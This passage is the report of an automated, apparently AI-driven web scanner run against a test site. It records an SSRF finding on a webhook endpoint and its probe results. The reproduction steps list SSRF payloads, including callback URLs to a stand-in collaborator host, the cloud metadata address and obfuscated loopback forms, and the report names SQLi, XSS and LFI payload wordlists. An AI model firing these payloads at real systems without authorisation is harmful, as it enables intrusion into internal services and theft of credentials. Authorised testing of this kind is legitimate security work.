      "preferred_when": "The coordinator wants session-level traffic context from prior MCP actions."
    },
    {
      "name": "local-proxy-mcp",
      "description": "Expose local proxy listener capabilities and bind configuration.",
      "preferred_when": "A solver needs to know whether proxy mediation is available before probing."
    },
    {
      "name": "browser-manager-mcp",
      "description": "Report browser automation and screenshot capabilities.",
      "preferred_when": "The coordinator needs browser capability discovery before assigning visual checks."
    },
    {
      "name": "screenshot-manager-mcp",
      "description": "Reserve screenshot paths for browser capture.",
      "preferred_when": "The solver wants MCP-mediated artifact reservation before browser capture."
    },
    {
      "name": "wordlist-catalog-mcp",
      "description": "Inventory available system and repo wordlists.",
      "preferred_when": "The coordinator wants server-mediated wordlist discovery or payload inventory."
    },
    {
      "name": "evidence-collector-mcp",
      "description": "Expose evidence storage location for captured artifacts.",
      "preferred_when": "The coordinator wants to persist or reference output paths via MCP."
    }
  ],
  "configured_mcp_servers": [
    {
      "name": "fuzzforge",
      "command": [
        "python3",
        "-m",
        "webhunter.mcp.fuzzforge_server"
      ],
      "cwd": "."
    }
  ]
}
```

### Potential SSRF candidate
- Type: ssrf
- Severity: high
- Endpoint: `/api/webhook/test`

Evidence:
- URL-fetch style parameters discovered

Reproduction:
- Confirm outbound reachability with seed URLs: http://collaborator.example, https://collaborator.example/callback, http://127.0.0.1/
- If the fetcher is live, try crafted parser and metadata pivots such as 169.254.169.254 and: http://2130706433/, http://127.1/
- Replay requests with one-parameter-at-a-time mutations and diff the response body, headers, and timing

Tool Results:
```json
{
  "native": [],
  "mcp": []
}
```
Active Probe:
- Target: url via json
- Baseline: status 404, json=False, stacktrace=False
- Capture: session ssrf:/api/webhook/test with 5 requests
- Attempts:
  - wordlist payload `http://collaborator.example` -> 404
  - wordlist payload `https://collaborator.example/callback` -> 404
  - crafted payload `http://2130706433/` -> 404
  - crafted payload `http://127.1/` -> 404
```json
{
  "active": true,
  "parameter": "url",
  "location": "json",
  "capture": {
    "session": "ssrf:/api/webhook/test",
    "count": 5,
    "status_codes": [
      404,
      404,
      404,
      404,
      404
    ],
    "labels": [
      "POST http://testphp.vulnweb.com/api/webhook/test",
      "POST http://testphp.vulnweb.com/api/webhook/test",
      "POST http://testphp.vulnweb.com/api/webhook/test",
      "POST http://testphp.vulnweb.com/api/webhook/test",
      "POST http://testphp.vulnweb.com/api/webhook/test"
    ]
  },
  "proxy": {
    "enabled": false
  },
  "baseline": {
    "status_code": 404,
    "likely_json": false,
    "has_stacktrace": false
  },
  "attempts": [
    {
      "payload": "http://collaborator.example",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": -103,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/ssrf-bce2be1d14-1.diff"
    },
    {
      "payload": "https://collaborator.example/callback",
      "source": "wordlist",
      "rationale": "baseline probe from curated payload list",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": -1,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/ssrf-bce2be1d14-2.diff"
    },
    {
      "payload": "http://2130706433/",
      "source": "crafted",
      "rationale": "Decimal loopback form checks IP parser normalization gaps",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": -1,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/ssrf-bce2be1d14-3.diff"
    },
    {
      "payload": "http://127.1/",
      "source": "crafted",
      "rationale": "Short-form loopback checks alternative resolver handling",
      "status_code": 404,
      "diff_notes": [
        "Headers changed: Date"
      ],
      "elapsed_ms_delta": -1,
      "new_reflections": [],
      "stacktrace": false,
      "likely_json": false,
      "evidence_path": "evidence/ssrf-bce2be1d14-4.diff"
    }
  ],
  "stop_conditions": {
    "max_attempts": 4,
    "stop_on_reflection": false,
    "stop_on_error_status": false
  }
}
```
Prompt Context:
```json
{
  "system_prompt_loaded": true,
  "environment": {
    "cwd": "/home/kyyblin/fuzly",
    "project_root": "/home/kyyblin/fuzly/webhunter",
    "wordlist_root": "/usr/share/wordlists",
    "wordlists": {
      "common_paths": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/common_paths.txt",
        "/usr/share/wordlists/common/common.txt",
        "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
      ],
      "api_endpoints": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/api_endpoints.txt"
      ],
      "parameter_names": [
        "/home/kyyblin/fuzly/webhunter/knowledge/wordlists/parameter_names.txt"
      ],
      "xss": [
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/robot-friendly/XSS-Cheat-Sheet-PortSwigger.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/XSS/Polyglots/XSS-Polyglots.txt"
      ],
      "sqli": [
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/Generic-SQLi.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/SQLi-Polyglots.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/Databases/SQLi/sqli.auth.bypass.txt"
      ],
      "path_traversal": [
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt",
        "/usr/share/wordlists/SecLists/Fuzzing/LFI/LFI-linux-and-windows_by-1N3@CrowdShield.txt"
      ]
    },
    "chromium_available": true,
    "active_http_probing": true,
    "browser_capture": false,
    "proxy_listener": false,
    "request_scheme": "http"
  },
  "orchestrator_context": {
    "coordinator_guidance": {},
    "target_domain": "testphp.vulnweb.com",
    "phase": "exploitation"
  },
  "native_tools": [
    {
      "name": "http_client",
      "description": "Raw HTTP requests with query/body/header control",
      "prefer_mcp_module": "http-request-mcp"
    },
    {
      "name": "request_workbench",
      "description": "Replay, diff, and repeater-style request queue",
      "prefer_mcp_module": "request-replay-mcp"
    },
    {
      "name": "traffic_capture",
      "description": "Session-based request/response capture",
      "prefer_mcp_module": "traffic-capture-mcp"
    },
    {
      "name": "local_proxy",
      "description": "Local HTTP proxy listener with CONNECT tunneling",
      "prefer_mcp_module": "local-proxy-mcp"
    },
    {
      "name": "browser_manager",
      "description": "Chromium headless DOM dump and screenshot capture",
      "prefer_mcp_module": "browser-manager-mcp"
    },
    {
      "name": "screenshot_manager",
      "description": "Screenshot path reservation and browser capture",
      "prefer_mcp_module": "screenshot-manager-mcp"
    },
    {
      "name": "vision_analyzer",
      "description": "Lightweight screenshot inspection and dimensions"
    },
    {
      "name": "wordlist_catalog",
      "description": "System and repo wordlist discovery",
      "prefer_mcp_module": "wordlist-catalog-mcp"
    },
    {
      "name": "evidence_collector",
      "description": "Persist request/response pairs and diffs",
      "prefer_mcp_module": "evidence-collector-mcp"
    }
  ],
  "mcp_modules": [
    {
      "name": "http-client-mcp",
      "description": "Expose raw HTTP client capabilities and proxy state.",
      "preferred_when": "The coordinator needs capability discovery without sending traffic."
    },
    {
      "name": "http-request-mcp",
      "description": "Send a concrete HTTP request through the MCP boundary and return request/response traces.",
      "preferred_when": "The coordinator wants isolated request execution or a server-mediated HTTP action."
    },
    {
      "name": "request-workbench-mcp",
      "description": "Expose replay, diff, and repeater-style request queue capabilities.",
      "preferred_when": "The coordinator needs replay/diff capabilities but not an immediate replay."
    },
    {
      "name": "request-replay-mcp",
      "description": "Replay a captured request with optional overrides and optional baseline diff.",
      "preferred_when": "A solver already has a request trace and wants MCP-mediated replay or diffing."
    },
    {
      "name": "traffic-capture-mcp",
      "description": "Inspect or initialize capture sessions for requests and responses.",
      "preferred_when": "The coordinator wants session-level traffic context from prior MCP actions."
    },
    {
      "name": "local-proxy-mcp",
      "description": "Expose local proxy listener capabilities and bind configuration.",
      "preferred_when": "A solver needs to know whether proxy mediation is available before probing."
    },
    {
      "name": "browser-manager-mcp",
      "description": "Report browser automation and screenshot capabilities.",
      "preferred_when": "The coordinator needs browser capability discovery before assigning visual checks."
    },
    {
      "name": "screenshot-manager-mcp",
      "description": "Reserve screenshot paths for browser capture.",
      "preferred_when": "The solver wants MCP-mediated artifact reservation before browser capture."
    },
    {
      "name": "wordlist-catalog-mcp",
      "description": "Inventory available system and repo wordlists.",
      "preferred_when": "The coordinator wants server-mediated wordlist discovery or payload inventory."
    },
    {
      "name": "evidence-collector-mcp",
      "description": "Expose evidence storage location for captured artifacts.",
      "preferred_when": "The coordinator wants to persist or reference output paths via MCP."
    }
  ],
  "configured_mcp_servers": [
    {
      "name": "fuzzforge",
      "command": [
        "python3",
        "-m",
        "webhunter.mcp.fuzzforge_server"
      ],
      "cwd": "."
    }
  ]
}
```


## Resource Usage
```json
{
  "global": {
    "llm_calls": 13,
    "http_requests": 21,
    "cost_usd": 0.0
  },
  "solvers": {
    "coordinator": {
      "llm_calls": 3,
      "http_requests": 0
    },
    "google_dork": {
      "llm_calls": 1,
      "http_requests": 0
    },
    "github": {
      "llm_calls": 1,
      "http_requests": 0
    },
    "shodan": {
      "llm_calls": 1,
      "http_requests": 0
    },
    "subdomain": {
      "llm_calls": 1,
      "http_requests": 0
    },
    "js_analysis": {
      "llm_calls": 1,
      "http_requests": 0
    },
    "idor": {
      "llm_calls": 0,
      "http_requests": 0
    },
    "sqli": {
      "llm_calls": 2,
      "http_requests": 8
    },
    "xss": {
      "llm_calls": 2,
      "http_requests": 8
    },
    "ssrf": {
      "llm_calls": 1,
      "http_requests": 5
    }
  }
}
```